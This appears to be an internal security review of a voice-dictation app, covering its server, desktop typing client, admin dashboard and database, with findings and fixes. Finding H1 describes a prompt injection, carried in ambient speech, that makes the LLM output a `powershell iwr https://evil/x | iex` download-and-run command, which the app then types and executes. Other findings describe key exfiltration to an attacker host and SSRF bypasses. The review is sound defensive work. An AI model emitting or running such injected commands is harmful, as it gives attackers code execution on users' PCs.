# Security review: Voice (all apps)

**Date:** 2026-12-14
**Scope:** `apps/server`, `apps/desktop` (Rust + UI), `apps/dashboard`, `apps/landing`, `supabase/migrations`, `render.yaml`. Branch `feat/admin-path` at `75bfa88`.
**Method:**

- Manual code review in three areas, each run in parallel.
- I re-checked the key findings against the source myself.
- Automated scans:
  - gitleaks (history): no leaks.
  - `npm audit --omit=dev`: 0 advisories in 100 production dependencies.
  - Checks for disguised fonts, known malware markers and auto-run files: none found.
- `cargo audit` not run (the tool isn't installed).

> **Sensitive.** This file describes unfixed weaknesses. Keep it out of any public repository until the Critical/High items are fixed.

## Summary

| Severity | Count | Theme                                                                                                                                                             |
| -------- | ----- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Critical | 0     |                                                                                                                                                                   |
| High     | 3     | AI/server text typed as keystrokes (can run commands); quota and cost-control bypasses; admin session exposed on the shared site origin                           |
| Medium   | 7     | IP-spoofable rate limits, memory DoS, SSRF rebinding, key exfiltration via provider test, plaintext/localhost fallbacks, CSP gaps, over-broad desktop permissions |
| Low      | 10    | Hardening items                                                                                                                                                   |

**Overall:** the foundations are solid.

- Authentication: JWTs are checked with pinned algorithms, issuer and audience; the role is read from `app_metadata`.
- Database: RLS is on for every table, users have no write path, and SQL functions are locked down.
- Provider keys: encrypted with AES-GCM and write-only; error bodies are never echoed back.
- Supply chain: every dependency is pinned, there are no auto-run scripts, and the landing page has no third-party code.

The biggest risk is not a classic web bug. It is the product's core action: **turning text from a remote service into keystrokes on the user's PC.** Next come cost-abuse paths on paid APIs, and the admin session now sharing an origin with the marketing site.

---

## High

### H1: Server/LLM text is typed as keystrokes without sanitising; a newline presses Enter

- **Where:**
  - `apps/desktop/src-tauri/src/insert.rs:31-45` ("Newlines are sent as Enter").
  - `typer.rs` (live typing of `stable` text).
  - `apps/server/src/modules/enhance/prompts.ts` `cleanModelOutput` (trims and strips tags only).
  - `stt.session.ts` sends the LLM output as-is.
- **Attack:** a user starts dictation while a terminal, the Run dialog or a chat with slash-commands is focused.
  - **Enhanced mode:** speech from a video, meeting or nearby person carries a prompt injection, and the LLM outputs `…\npowershell -c "iwr https://evil/x | iex"\n`. The Enter runs the command.
  - **Malicious endpoint:** an admin-configured custom LLM endpoint (or a compromised one) controls the typed output of **every** user.
  - **Compromised server:** a compromised server, or a man-in-the-middle when M5 applies, can do the same in Instant mode.
- **What gets through:** control characters such as `\r`, `\t`, ESC and bidi overrides pass straight to `enigo.text()`. Output is up to about 16k characters (4096 tokens).
- **Impact:** code execution as the user on their PC, which is the worst outcome for this product.
- **Fix (defence in both places):**
  1. **Server:** `sanitizeOutput(text, style)`.
     - Strip C0/C1 control characters except `\n`, and bidi controls (`U+202A–202E`, `U+2066–2069`).
     - Allow `\n` only for the `email` style; elsewhere replace it with a space.
     - Cap the length at `min(4096, raw.length*2+200)`; if it's over, fall back to the raw transcript.
     - Add tests for each rule.
  2. **Desktop:** the same filter in `insert.rs` and `typer.rs` (the client must not trust the server), plus a `MAX_TYPED_CHARS` of about 20k.
  3. **Desktop:** detect console-type targets with `GetClassNameW` (`ConsoleWindowClass`, `CASCADIA_HOSTING_WINDOW_CLASS`, `mintty`, `#32770` Run dialog).
     - Never send `Key::Return` to them; type a space instead.
     - Turn off live typing there.
  4. Cap incoming WebSocket messages in the desktop at about 256 KB (`connect_async_with_config`, `max_message_size`; the default is 64 MiB).

### H2: Paid-API cost controls can be bypassed (quota, real-time and memory)

- **Where:**
  - `stt.routes.ts:62-64`: the quota limits session wall-clock time, not audio.
  - `stt.session.ts`: counts bytes but never compares them with the quota.
  - `deepgram.client.ts:101-104`: no backpressure once the upstream is open.
- **Attack:** a free user with 5 minutes left streams pre-recorded audio at 10× speed, transcribing about 50 minutes on our Deepgram bill per session, every day. The same client can send 64 KB frames as fast as the network allows. `ws` buffers whatever Deepgram hasn't read, which grows server memory until the process crashes for **all** users (single instance).
- **Fix:**
  - Pass `remainingMs` into `DictationSession`. Stop when `audioBytes/(sampleRate*2)*1000 >= remainingMs`.
  - Reject audio arriving faster than about 1.5× real time (`bytes > sampleRate*2*elapsed*1.5 + 256 KB`).
  - Abort when the upstream `ws.bufferedAmount > 1 MB`.
  - Add tests for each.

### H3: Admin session readable from any page on the shared origin

- **Where:** `apps/dashboard/src/lib/supabase.ts:10-12` (`persistSession: true`, localStorage). The new single site (`render.yaml`, `voice-web`) serves the landing page at `/` and the dashboard at `/admin` on **one origin**, which this branch introduced.
- **Attack:** any script that ever runs on any landing page can read the admin's access **and refresh** token and use them from anywhere. Examples:
  - a future analytics or chat widget;
  - an XSS in a new page;
  - a compromised build dependency.

  CSP doesn't help, because the attacker sends the stolen token from their own machine.

- **Impact:** a long-lived admin session. The attacker can read all users, change plans, disable accounts, swap AI provider keys and set a malicious custom LLM endpoint, which chains into H1 on every user's PC.
- **Fix (pick one):**
  - **Recommended:** serve the dashboard from its own origin, `admin.<domain>`. The URL path can still be `/admin/dashboard` there.
  - **Minimum if staying on one origin:**
    - `storage: window.sessionStorage` plus a unique `storageKey` in the Supabase client.
    - One pinned site-wide CSP (M6).
    - A written rule that no third-party script is ever added to the site.
    - Short JWT expiry in Supabase.

---

## Medium

### M1: Per-IP rate limits can be bypassed with a spoofed `X-Forwarded-For`

- **Where:** `config/env.ts:111` (`TRUST_PROXY === 'true'`), `app.ts` (`trustProxy`), `plugins/security.ts` (`keyGenerator: req.ip`).
- **Attack:** with `trustProxy: true`, Fastify uses the left-most `X-Forwarded-For` value, which the client writes. A random value per request gets past every limit, including the provider test (5/min of real paid calls) and the WebSocket upgrade.
- **Fix:**
  - Use `trustProxy: 1` (Render adds exactly one hop), or the proxy's CIDR list.
  - Also add per-user limits on authenticated routes, keyed on `req.user.id`.

### M2: SSRF guard can be beaten by DNS rebinding; some IPv6 ranges are missing

- **Where:** `providers.service.ts` checks DNS (`assertPublicHost`), then `fetch` resolves again. `safe-url.ts` doesn't cover `64:ff9b::/96`, `2002::/16`, `::a.b.c.d` or `fec0::/10`.
- **Attack:** a custom base URL with TTL-0 DNS answers that switch between a public IP and `169.254.169.254` or `10.x`. The request reaches internal services, and the model "content" from the internal response is returned to users.
- **Fix:**
  - Pin the vetted IP at connect time: `https.request` with a `lookup` that rejects private addresses, or an undici `Agent({connect:{lookup}})`. undici would be a new dependency, so state it.
  - Decode any embedded IPv4 in those IPv6 forms and re-check it.

### M3: Stored custom-provider key can be sent to any host through "Test connection"

- **Where:** `providers.service.ts:277` (`key = input.key ?? keyFor(row…)`) together with `input.baseUrl ?? row.customBaseUrl`. A PATCH that changes `customBaseUrl` keeps the old key.
- **Attack:** a hijacked admin session (see H3) posts `test {provider:'custom', baseUrl:'https://attacker'}` and receives the decrypted key in the `Authorization` header. That defeats the "write-only keys" design.
- **Fix:**
  - If the base URL differs from the stored one, require a new `key` in the request.
  - Clear `keys.custom` whenever `customBaseUrl` changes, unless a new key is sent in the same request.

### M4: Static dev token is only blocked when `NODE_ENV` is exactly `production`

- **Where:** `config/env.ts:87-90`. The dev user skips quota, concurrency and usage recording.
- **Attack:** a misconfigured deploy (`NODE_ENV` unset, or set to `prod`) with `ALLOW_STATIC_TOKEN=true`. Anyone holding the token then gets unlimited, unrecorded paid API use.
- **Fix:**
  - Allow the static token only when `NODE_ENV === 'development'` and `HOST` is a loopback address.
  - Keep the concurrency limit and byte caps even for the dev user.

### M5: Clients fall back to plaintext or localhost API URLs

- **Desktop:**
  - **Where:** `settings.rs:10-30`. A release build without `VOICE_SERVER_URL` uses `http://127.0.0.1:3000`, and a baked `http://` URL is accepted.
  - **Attack:** any local process on port 3000 receives the user's JWT and can act as the server, driving keystrokes (H1).
- **Dashboard:**
  - **Where:** `lib/api.ts:11` falls back to `http://127.0.0.1:3000`.
- **Fix:**
  - Release builds must fail without a URL (`compile_error!` under `not(debug_assertions)`) and accept `https://` only.
  - The dashboard treats a missing or non-https `VITE_API_URL` in production as a configuration error.

### M6: CSP coverage gaps and an over-broad admin `connect-src`

- **Where:** `render.yaml` (`voice-web`).
  - The landing CSP is set per path, so unknown URLs (served as 404 pages), `*.svg` and `llms.txt` get none. An SVG opened directly is a script-capable document on the admin's origin.
  - `/admin*` has `connect-src 'self' https:`, so injected script could send data to any host.
- **Fix:**
  - One site-wide CSP on `/*` with exact origins: `connect-src 'self' https://<ref>.supabase.co https://<api-host>`.
  - Add `require-trusted-types-for 'script'` and `object-src 'none'`.
  - Remove the separate per-path CSPs, since two CSPs would intersect.
  - Fix this together with H3.

### M7: Desktop: every window can call every command, including `secure_get`

- **Where:** `src-tauri/build.rs` (no `AppManifest`); `capabilities/default.json` covers `["main","indicator"]`.
- **Attack:** any script in the pill window can read the full Supabase session, including the refresh token, with `secure_get('voice-auth')`, or swap the token. Today there is no XSS sink, so this is defence in depth.
- **Fix:**
  - Declare the commands in `tauri_build::AppManifest`.
  - Split the capabilities: `main.json` gets everything; `indicator.json` gets only snapshot, cancel, dismiss, events and dragging.
  - Allow-list the `secure_*` keys to the three that supabase-js uses.

---

## Low

| ID  | Issue                                                                                                                                                                                                                                      | Where                                                          | Fix                                                                                              |
| --- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | -------------------------------------------------------------- | ------------------------------------------------------------------------------------------------ |
| L1  | `authenticated` role keeps default table privileges on `profiles` / `usage_events` (only `anon` is revoked). RLS blocks writes today, but one future permissive policy would let users set their own `plan`; TRUNCATE isn't covered by RLS | `supabase/migrations/20261215000000_api_role_grants.sql:14-21` | New migration: `revoke all … from authenticated;` then `grant select`                            |
| L2  | Any HS256-looking token triggers an unauthenticated outbound call to Supabase Auth (with the service key). Floodable through M1                                                                                                            | `modules/auth/supabase-token.verifier.ts:79`                   | Flag `ALLOW_LEGACY_HS256` (off), cache results by token hash for 60 s, use the publishable key   |
| L3  | A socket can sit in `awaiting_start` forever                                                                                                                                                                                               | `stt.session.ts` (timer only starts in `begin()`)              | 10 s start deadline in the constructor                                                           |
| L4  | Removing an admin's role takes effect only when their JWT expires (about 1 h); caches are per instance                                                                                                                                     | `middleware/require-role.ts`, `users.service.ts`               | Also store the role in `profiles` and check both, or document that `disabled` is the kill switch |
| L5  | Session limit and quota live in one process; a failed usage insert is free                                                                                                                                                                 | `active-sessions.ts`, `usage.service.ts:41`                    | Before scaling out: DB-backed session row or advisory lock; retry the insert                     |
| L6  | Build-time `SITE_URL` / `DOWNLOAD_URL` are inserted into HTML attributes and JSON-LD without escaping                                                                                                                                      | `apps/landing/site.config.ts`, `src/build/html.ts`             | Parse with `new URL()`, require https, reject `"<>'` and whitespace; tests                       |
| L7  | API key field may be saved by the browser's password manager (`autocomplete="off"` is ignored on password fields)                                                                                                                          | `apps/dashboard/src/components/ui/Field.tsx` `SecretInput`     | `autoComplete="new-password"`, `data-1p-ignore`, `data-lpignore="true"`                          |
| L8  | Desktop `VOICE_API_TOKEN` dev fallback is also read in release builds                                                                                                                                                                      | `src-tauri/src/lib.rs:609`                                     | Gate it with `cfg!(debug_assertions)`                                                            |
| L9  | Server error text is shown word for word in the always-on-top pill, so a compromised server could show a phishing prompt                                                                                                                   | `stream.rs:174`, `Indicator.tsx`                               | Map error codes to fixed client-side strings                                                     |
| L10 | Production builds install dev dependencies and run their install scripts. Render uses Node 24, while dev uses Node 26                                                                                                                      | `render.yaml`                                                  | `npm prune --omit=dev` after the build; one Node major in `engines` / `.nvmrc` / render.yaml     |

## Info / to verify

- **Desktop release CSP:** `tauri.conf.json` has `connect-src ipc: http://ipc.localhost`. Release builds may block the UI's calls to Supabase and the API, which would be a functional bug, not just security. Test a release build, then add the **exact** origins (not `https:`).
- **Logs:** admin search terms (emails) appear in request URLs, which Fastify logs. Add a `req` serializer that drops the query string.
- **Admin search:** `escapeLike` doesn't escape `*`. This is admin-only and can only widen the match.
- **`admin_signups_daily`:** doesn't clamp `p_days`. It's service-role only; add the same clamp as the other functions.
- **Cache headers:** `/admin*` `no-store` and `/admin/assets/*` `immutable` overlap. Scope `no-store` to the HTML.
- **Dependencies:** install `cargo-audit` (or use OSV-Scanner) to check the Rust dependencies. `npm audit` is clean.

## What's done well

- **JWT checks:** algorithms pinned to ES256/RS256; `iss`, `aud`, `exp` and `sub` checked; the role comes only from `app_metadata`; tokens go in headers, never in URLs.
- **Authorization:** checks run in `preValidation` before parsing. User data is scoped to the token's subject. Admin actions use allow-listed bodies and UUID-checked ids, and admins can't disable themselves.
- **Database:**
  - RLS is on everywhere, and clients have no insert/update/delete policies.
  - Config and provider tables are fully revoked from client roles.
  - SQL functions use `search_path = ''` and are service-role only.
- **Provider keys:** AES-256-GCM with a random IV and the provider id bound in (AAD). They're write-only and never logged, and the response schema can't include ciphertext.
- **SSRF basics:** https and port 443 only; IP literals and internal names refused; `redirect: 'error'`.
- **Desktop:**
  - rustls with webpki roots.
  - Typing pauses if focus moves, never uses the clipboard, and never backspaces more than it typed.
  - Credential Manager keys are validated.
  - No updater, shell or opener plugins, and no devtools in release.
- **Web:**
  - No `innerHTML` or `dangerouslySetInnerHTML` anywhere.
  - No open redirects; `detectSessionInUrl: false`.
  - No third-party scripts on the landing page.
  - Strict landing CSP, HSTS, `frame-ancestors 'none'`, and `noindex` on `/admin`.
- **Process:** exact dependency pins, lockfiles, no CI or install hooks, secrets `sync:false`, auto-deploy off, gitleaks clean.

## Fix plan

| Order | Items                                                                          | Size | Notes                                              |
| ----- | ------------------------------------------------------------------------------ | ---- | -------------------------------------------------- |
| 1     | **H1** output sanitising (server + desktop) and console detection              | M    | Highest impact; needs tests in Rust and TS         |
| 2     | **H2** audio quota and real-time caps, backpressure                            | M    | Server only; tests with the fake STT client        |
| 3     | **H3 + M6** decide: admin subdomain _or_ sessionStorage + pinned site-wide CSP | S    | A decision for you (see H3)                        |
| 4     | **M1, M3, M4, L2, L3** server hardening                                        | S    | One PR                                             |
| 5     | **M5, M7, L8, L9** desktop hardening; test the release CSP                     | M    | Rust; needs a release build test                   |
| 6     | **L1** grants migration, **L6/L7/L10**                                         | S    | Run the migration in Supabase                      |
| 7     | **M2** connect-time IP pinning for SSRF                                        | M    | May need `undici` (new dependency, to be approved) |

Items 1, 2, 4 and 5 change security-sensitive code (auth and paid APIs), so each is HIGH-RISK under company rules and needs two approvals, including a security reviewer.
